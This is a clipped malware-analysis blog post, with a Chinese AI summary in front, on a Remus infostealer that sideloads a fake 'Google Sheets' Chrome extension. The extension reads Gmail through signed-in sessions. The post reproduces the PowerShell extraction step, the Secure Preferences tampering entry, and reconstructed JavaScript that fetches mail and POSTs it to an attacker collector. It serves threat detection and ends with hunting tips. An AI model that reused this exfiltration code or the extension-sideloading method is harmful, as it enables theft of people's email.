---
title: "From Remus with Love: Fake Google Sheets Extension for Mail Collection"
source: https://invokere.com/posts/2026/11/from-remus-with-love-fake-google-sheets-extension-for-mail-collection/
source_host: invokere.com
clip_date: 2026-11-29T08:26:22+08:00
trace_id: 63a7be43-14a5-46a3-9eaf-9a534cbc2236
content_hash: 303a49270974048cf04ec715b4d76c4cf29a3818233b668ee0bfb7bba2be2704
status: synced
tags:
  - 恶意样本
  - 浏览器扩展
series: null
feed_source: Invoke RE
ai_summary: Remus 窃密木马通过在 `%TEMP%` 释放伪装成 Google Sheets 的 Chrome 扩展并篡改 `Secure Preferences`，借已登录 Gmail 会话读取邮件外传；所谓"Gmail 0-day"实为会话复用，无漏洞利用。
ai_summary_style: key-points
images_status:
  total: 2
  succeeded: 2
  failed_urls: []
notion_page_id: 42775244-d011-815d-b473-cced8b88bcfc
ioc:
  cves: []
  cwes: []
  hashes:
    - d7e027cf1c9989bd45ceeb3429e49cf5
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> Remus 窃密木马通过在 `%TEMP%` 释放伪装成 Google Sheets 的 Chrome 扩展并篡改 `Secure Preferences`，借已登录 Gmail 会话读取邮件外传；所谓"Gmail 0-day"实为会话复用，无漏洞利用。
> 
> - **投放与安装链：** Remus 将 ZIP 写入 `%TEMP%\<32位随机名>.zip`，用隐藏 PowerShell `Expand-Archive -Force` 解压，再由原生样本修改 Chrome `Local State` 与默认配置的 `Secure Preferences`（先备份为 `.bak`）。
> - **偏好篡改细节：** 新增项 `extensions.settings.cfmepkojgnkahbmgablgdahdomjdppgf`，`state=1`、`location=4`、`from_webstore=false`、`path` 指向 `%TEMP%`，权限 `alarms`/`storage` + `explicit_host: <all_urls>`；同时将 `extensions.ui.developer_mode` 设为 `true` 并重算 extension MAC、developer-mode MAC 和 `protection.super_mac`，删除原有加密哈希。
> - **扩展信息：** 名称 "Google Sheets"、版本 0.5.4、MV3、最低 Chrome 120、后台 `extension.js`、`incognito: not_allowed`、无 content script 与 UI；扩展 ID 由 manifest 公钥推出。
> - **Gmail 采集逻辑：** 以 `credentials: "include"` 请求 `mail.google.com/mail/u/0-9/feed/atom`（每次并发 2 个账户），对未读消息经 `view=att&attid=0&disp=comp` 抓取正文，MIME 解析优先纯文本，仅记录附件名而不外传附件；发送前后校验邮箱身份以防账户槽位漂移。
> - **外传与状态：** 表单 POST 到 collector 的 `/m`（与原生样本 C2 同源），字段 `id/title/content/mail/sender`，`id` 为硬编码 32 位十六进制 `d7e027cf1c9989bd45ceeb3429e49cf5`；闹钟 `mail-forwarding` 默认 60 秒，队列上限 200 条、每轮最多 8 次尝试，全失败则暂停投递，状态存 `mailForwardingV1` / `mailAckV1:`。

## Introduction

On November 23 2026, we observed a Remus sample that dropped a Chrome extension masquerading as Google Sheets in our [Assemblyline and CAPEv2 pipeline](https://training.invokere.com/assemblyline). This consisted of a PowerShell process extracting a ZIP into the user’s temporary directory. After that, the Remus executable edited Chrome’s `Secure Preferences` to register the extension and enable developer mode.

Its background JavaScript checks signed-in Gmail accounts, retrieves message contents, and prepares them for delivery to an attacker-controlled server.

We recovered the extension files, the PowerShell transcript, and Chrome’s preference files before and after modification. That was enough to follow the installation attempt and work through the Gmail collection code. This was [advertised as a “Gmail 0-day”](https://www.infostealers.com/article/remus-stealer-markets-persistent-gmail-access-hudson-rock-investigates/) by the Malware-as-a-Service (MaaS) author, however, there does not appear to be any vulnerabilities being exploited by the extension.

## A Bit of Remus Background

Remus is a Windows infostealer sold as a MaaS. Subscribers build their own payloads and arrange delivery, so different Remus infections can start with very different lures and loaders.

[Gen Threat Labs tracks Remus as a 64-bit variant of Lumma](https://www.gendigital.com/blog/insights/research/remus-64bit-variant-of-lumma-stealer), with campaigns appearing around January–February 2026. Its analysis identified transitional test builds named Tenzor and linked the families through shared string obfuscation, anti-VM checks, syscall handling, and a distinctive browser Application-Bound Encryption bypass.

Remus can protect its embedded C2 configuration with ChaCha20 and use an Ethereum smart contract to resolve a fallback endpoint, a technique commonly called EtherHiding.

There has also been reporting on Remus advertising [Gmail access functionality](https://www.infostealers.com/article/remus-stealer-markets-persistent-gmail-access-hudson-rock-investigates/) that indicated it could maintain access after password resets and session termination. The extension here is highly likely the Gmail-reading implementation discussed.

## Chrome Extension Installation and Workflow

The Chrome extension installation and execution sequences are:

[![Observed installation attempt: Remus drops an extension archive, hidden PowerShell extracts it, and native Remus modifies Chrome preferences. Chrome loading the extension was not confirmed.](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/11/bf8bb3bfda8cad4c.svg)](https://invokere.com/images/blogs/remus/installation-flow.svg)

[![Conditional Gmail collection flow from recovered code: discover accounts, queue unread messages, retrieve message contents and post selected fields to the collector. Successful exfiltration was not observed.](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/11/a92ad15e3ac531d8.svg)](https://invokere.com/images/blogs/remus/gmail-collection-flow.svg)

The first sequence was captured during execution. The second comes from static analysis of the recovered JavaScript.

## PowerShell Decompression

During execution Remus wrote a ZIP archive to:

```text
C:\Users\[User]\AppData\Local\Temp\cfmepkojgnkahbmgablgdahdomjdppgf.zip
```

It then started PowerShell with the command:

```powershell
powershell -command "Expand-Archive -Path 'C:\Users\[User]\AppData\Local\Temp\cfmepkojgnkahbmgablgdahdomjdppgf.zip' -DestinationPath 'C:\Users\[User]\AppData\Local\Temp\cfmepkojgnkahbmgablgdahdomjdppgf' -Force"
```

PowerShell extracted the files and the Chrome changes that followed were made by the native Remus executable.

## Editing Chrome’s Preferences

After extraction, Remus opened Chrome’s `Local State`, read the default profile’s `Secure Preferences`, copied it to `Secure Preferences.bak`, and overwrote the original.

The following entry was added to Secure Preferences:

```text
extensions.settings.cfmepkojgnkahbmgablgdahdomjdppgf
```

With the following fields:

```json
{
  "state": 1,
  "location": 4,
  "from_webstore": false,
  "path": "C:\\Users\\[User]\\AppData\\Local\\Temp\\cfmepkojgnkahbmgablgdahdomjdppgf",
  "active_permissions": {
    "api": ["alarms", "storage"],
    "explicit_host": ["<all_urls>"]
  }
}
```

This entry pointed Chrome at the extracted directory and marked the extension enabled. Remus also set `extensions.ui.developer_mode` to `true` and changed the extension settings MAC, developer-mode MAC, and `protection.super_mac`. The previous developer-mode encrypted hash was removed.

## “Google Sheets”

The extracted manifest for the extension contains:

| Field | Value |
| --- | --- |
| Name | Google Sheets |
| Version | 0.5.4 |
| Manifest version | 3   |
| Minimum Chrome version | 120 |
| Background worker | extension.js |
| Permissions | storage, alarms |
| Host access | `<all_urls>` |
| Incognito | not_allowed |

The description reads:

> Edit, create, and view your documents, spreadsheets, and presentations — all without internet access.

The manifest declares no content scripts or visible extension UI. The work happens in `extension.js`, running as a background service worker.

The manifest’s public key yields the extension ID:

```text
cfmepkojgnkahbmgablgdahdomjdppgf
```

## Working Through the JavaScript

The original `extension.js` is obfuscated with Obfuscator.io which our Assemblyline instance deobfuscated with our JsJaws service.

Much of the file is XML/DOM library code used to parse the Gmail Atom feed. The useful starting points are the service-worker initialization, alarm registration, and network calls.

The collection loop is straightforward:

1.  Find accessible Gmail accounts.
2.  Read their unread-message feeds.
3.  Queue messages it has not already processed.
4.  Fetch and parse each message.
5.  Send the selected fields to the collector.
6.  Save delivery state and retry failures later.

The code excerpts below use simplified variable names in place of the obfuscated identifiers.

## Reusing the Gmail Session

Gmail requests use these options:

```javascript
// Request options, with the redirect variable renamed for readability.
{
  method: "GET",
  credentials: "include",
  cache: "no-store",
  redirect: followRedirects ? "follow" : "manual",
  signal: AbortSignal.timeout(8000)
}
```

It checks account indexes 0 through 9, two at a time, using:

```text
https://mail.google.com/mail/u/<account-index>/feed/atom
```

For each accessible feed, it tracks the mailbox address and message identifiers.

## Fetching the Message Body

Once it has a message ID, the extension requests:

```text
https://mail.google.com/mail/u/<account-index>/?view=att&th=<message-id>&attid=0&disp=comp&safe=1&zw&cacheCounter=<timestamp>
```

It checks the expected mailbox identity before and after retrieval. That helps avoid associating a message with the wrong account if the signed-in account slots change.

The response goes through a MIME parser that handles transfer encodings, plain text, and HTML. Where usable plain text is available, it prefers that. Otherwise, it can extract text from HTML.

Attachments are handled differently. The parser records their names and skips them when building the message text. The outgoing payload includes neither attachment binaries nor the attachment-name list.

## Sending the Mail Out

The configured collector uses HTTPS and the path `/m`. Its origin also appears in the native Remus sample’s recovered C2 configuration.

For a new message, the extension builds this payload:

```javascript
// Reconstructed with simplified identifiers.
const payload = {
  id: configuredId,
  title: message.subject,
  content: message.text,
  mail: mailboxAddress,
  sender: message.sender
};
```

The configured `id` is a hard-coded 32-character hexadecimal value `d7e027cf1c9989bd45ceeb3429e49cf5`. We have not established whether it identifies an affiliate, campaign, customer, or victim.

Delivery uses a URL-encoded POST:

```javascript
// Reconstructed with simplified identifiers.
fetch(collectorEndpoint, {
  method: "POST",
  credentials: "omit",
  redirect: "error",
  cache: "no-store",
  headers: {
    "Content-Type": "application/x-www-form-urlencoded;charset=UTF-8",
    "Idempotency-Key": messageKey
  },
  body: new URLSearchParams(payload).toString(),
  signal: AbortSignal.timeout(10000)
});
```

## Queues, Retries, and Startup

The service worker creates a repeating alarm named `mail-forwarding`. The default interval is one minute. It also registers startup and installation listeners and attempts a collection tick immediately after initialization.

State is stored under `mailForwardingV1`, with acknowledgment records prefixed `mailAckV1:`. The extension restricts local and session storage access to trusted extension contexts.

The queue holds up to 200 messages. Each cycle allows up to eight pending-message processing attempts. When all attempts fail then delivery is paused.

## What to Hunt For

The best host-side lead is the combination of archive extraction and profile modification:

-   An unexpected executable starts hidden PowerShell with `Expand-Archive`.
-   The extracted directory contains `manifest.json` and JavaScript.
-   The same executable writes Chrome’s `Secure Preferences`.
-   A new unpacked extension points into `%TEMP%`, alongside developer-mode and integrity-metadata changes.
-   Installed extension with the ID `cfmepkojgnkahbmgablgdahdomjdppgf`

Also look for extensions installed from %TEMP%, version `0.5.4`, and background code combining Gmail feed access with exfiltration to an unrelated domain.

## Conclusion

Stealers continue to innovate to bypass session restrictions and techniques used to prevent session hijacking in modern browser environments. In this instance, a Chrome extension is installed to bypass these restrictions to collect Gmail messages without the need to steal the session itself. We will likely continue to see these types of innovations from popular MaaS platforms as defenders continue to attempt to prevent them.

## IOCs and Artifact Appendix

The sample hashes, extension identifiers, installation paths and collector-related artifacts are available on our [community malware repository](https://github.com/Invoke-RE/community-malware-research/tree/main/Research/Information_Stealers/Remus).

## Additional References

-   [Chrome extension service workers](https://developer.chrome.com/docs/extensions/develop/concepts/service-workers)
-   [Chrome extension permissions](https://developer.chrome.com/docs/extensions/develop/concepts/declare-permissions)
-   [Chrome alarms API](https://developer.chrome.com/docs/extensions/reference/api/alarms)

## Interested in learning malware analysis?

Check out our training courses today

[Training Courses](https://training.invokere.com/)
